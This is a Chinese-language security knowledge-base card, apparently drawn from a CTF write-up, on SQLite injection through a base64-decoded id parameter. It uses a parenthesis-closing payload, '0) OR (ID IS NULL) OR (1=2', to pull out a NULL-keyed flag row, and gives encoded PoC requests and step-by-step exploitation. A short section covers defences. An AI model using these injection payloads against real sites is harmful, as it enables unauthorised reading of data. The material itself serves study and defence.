---
id: web-generic-sqli-sqlite-null-row-or-is-null-parenthesis-bypass
title: SQLite 注入借 OR (ID IS NULL) 钓出 NULL 主键行：0) OR (ID IS NULL) OR (1=2 闭合 AND 括号并令前支为假，base64 参数解码后直取 flag
type: scenario
domain: web
path: web/generic/sqli
technique: sqlite-null-row-or-is-null-parenthesis-closure
tags:
- sqli
- sqlite
- null
- operator-precedence
- parenthesis-closure
- base64
- union
cve: []
severity: high
confidence: medium
status: verified
created: '2026-12-21'
updated: '2026-12-21'
verification:
  verified_by: verifier-V1462
  verified_at: '2026-12-21T07:57:10+08:00'
  notes: 已对照原文全文核对（原文无图）：?id=MQ== 的 base64 参数、页面 hint 给出的查询骨架、0) OR (ID IS NULL) OR (1=2 的括号闭合与 AND/OR 优先级推导、单引号试探 MScj、base64 编码载荷（已验算编码一致）均与原文一致；卡内无靶站域名、flag 与作者信息。dedup 复核 new（related 5 为 SQLite 其它注入卡，非同链），未用 force 合理。未验证点：未复跑。
url: /docs/web/generic/sqli/web-generic-sqli-sqlite-null-row-or-is-null-parenthesis-bypass/
draft: false
kb_aliases:
- OR (ID IS NULL) 注入
- SQLite NULL 行 注入
- NULL 主键行 OR 注入
- base64 参数 SQL 注入 NULL
- 0) OR (ID IS NULL) OR (1=2
---

## 一句话结论

SQLite 查询 `WHERE (id IS NOT NULL) AND (ID = <base64解码后的输入> AND display = 1)` 中，输入被括号包在 `(ID = … AND display = 1)` 内、前面还有 `(id IS NOT NULL) AND`；页面提示（hint）把骨架直接告诉了你，按骨架闭合为 `0) OR (ID IS NULL) OR (1=2`，利用 `AND` 优先级得到 `(id IS NOT NULL AND ID = 0) OR (ID IS NULL) OR (1=2 AND display = 1)`——前支为假、第三支为假，中间 `ID IS NULL` 分支把主键为 NULL 的那一行（flag 行）单独钓出来。payload 做 base64 编码后放进 `?id=` 即可，不需要知道表名/列名。

## 原理

- **参数先 base64 解码再拼接**：URL `?id=MQ==` 解码得 `id=1`，说明后端 `base64_decode($_GET['id'])` 后拼进 SQL；base64 只是编码、不改变注入本质，记得把 payload 也 base64 编码。
- **提示泄露查询骨架**：页面描述给出 `WHERE (id IS NOT NULL) AND (ID = ? AND display = 1)`，即后台 SQL 为 `WHERE (id IS NOT NULL) AND (ID = base64_decode($_GET['id']) AND display = 1)`（`?` 处直接拼接）。
- **运算符优先级**：`AND` 高于 `OR`。payload `0) OR (ID IS NULL) OR (1=2` 拼接后：

  ```text
  WHERE (id IS NOT NULL) AND (ID = 0) OR (ID IS NULL) OR (1=2 AND display = 1)
  ```

  解析为 `((id IS NOT NULL) AND (ID = 0)) OR (ID IS NULL) OR ((1=2) AND display = 1)`。
- **为什么要 `OR (ID IS NULL)`**：flag 所在行的 `id` 为 NULL（`id IS NOT NULL` 这个条件本身是开发者用来「挡 NULL 行」的，但被 OR 分支反过来利用）；第一支 `ID = 0` 无命中、第三支 `1=2 AND display = 1` 恒假，只有 `ID IS NULL` 为真，返回该 NULL 行。
- **为什么用 `1=2` 收尾**：末尾 `0)` 之后剩下的 ` AND display = 1)` 需要被中和——写 `OR (1=2` 让 `(1=2 AND display = 1)` 恒假，同时 `1=2` 无关 display 的实际值，括号也恰好闭合。
- 单引号试探 `id=1'#`（base64 `MScj`）得到 `SQLite Database error please try again later.`，确认 SQLite 且错误被泛化。

## 触发条件

- 注入参数经 base64 解码后直接拼接进 SQLite 查询。
- 查询形如 `WHERE (id IS NOT NULL) AND (ID = <input> AND display = 1)`（输入被括号包裹、前面还有 `AND` 条件）。
- 目标表中存在主键/ID 为 NULL 的行（文章场景中即 flag 行）。
- 页面有 hint 或可通过报错/盲注推出查询骨架；错误回显被泛化为 `SQLite Database error…` 也不影响。

## 利用步骤

1. 看到 `?id=MQ==` → base64 解出 `id=1`，判定参数先解码再入 SQL。
2. 单引号试探：把 `1'#` base64 编码为 `MScj` 提交 → `SQLite Database error please try again later.`，确认 SQLite 注入。
3. 读取 hint：`WHERE (id IS NOT NULL) AND (ID = ? AND display = 1)`，得到括号骨架。
4. 按骨架闭合：`0) OR (ID IS NULL) OR (1=2`，base64 编码为 `MCkgT1IgKElEIElTIE5VTEwpIE9SICgxPTI=` 提交。
5. 查询命中 NULL 主键行，直接拿到 flag（文章实测）。

## PoC

```text
# 原始参数：?id=MQ==   → base64 解码 = id=1

# 1) 单引号试探
?id=MScj                          # "1'#"

# 2) 按 hint 骨架闭合钓 NULL 行
?id=MCkgT1IgKElEIElTIE5VTEwpIE9SICgxPTI=   # "0) OR (ID IS NULL) OR (1=2"
```

```sql
-- 拼接后的语句
WHERE (id IS NOT NULL) AND (ID = 0) OR (ID IS NULL) OR (1=2 AND display = 1)
-- 等价于
((id IS NOT NULL) AND (ID = 0)) OR (ID IS NULL) OR ((1=2) AND display = 1)
```

## 变体与关联

- 同族思路：[[web-generic-auth-login-query-or-and-precedence-missing-parens]]（AND/OR 优先级导致 OR 分支单独成立）、[[web-generic-sqli-boolean-blind-parenthesis-closure-discovery]]（闭合符靠差分确定）、[[web-generic-sqli-sqlite-metadata-enumeration-randomblob-timeblind]]（SQLite 元数据枚举/盲注）。
- 若没有 NULL 行可钓，或 hint 没有给出骨架，可按 [[web-generic-sqli-boolean-blind-parenthesis-closure-discovery]] 先定闭合，再走常规 union/盲注。
- base64 编码参数本身不构成防护：任意 payload 都能同样编码；若只过滤明文关键字，编码后即可绕过。
- 「开发者加的 `id IS NOT NULL` 反而可被 `OR (ID IS NULL)` 反向利用」是本题的巧点：任何以 NOT NULL / 正则等条件挡脏数据的写法，都可能被 OR 分支直接反转。

## 检测与防御

- 防御：参数化查询/预编译（base64 解码后仍要走占位符）；不要把查询骨架或 hint 暴露给用户；错误统一泛化（该站已泛化错误页，仍挡不住骨架泄露 + NULL 行）。
- 检测：对 base64 解码后的参数做 SQL 关键字检测（`OR`、`IS NULL`、`--`、`)`）；关注 `?id=` 等参数为 base64 长度异常的请求。
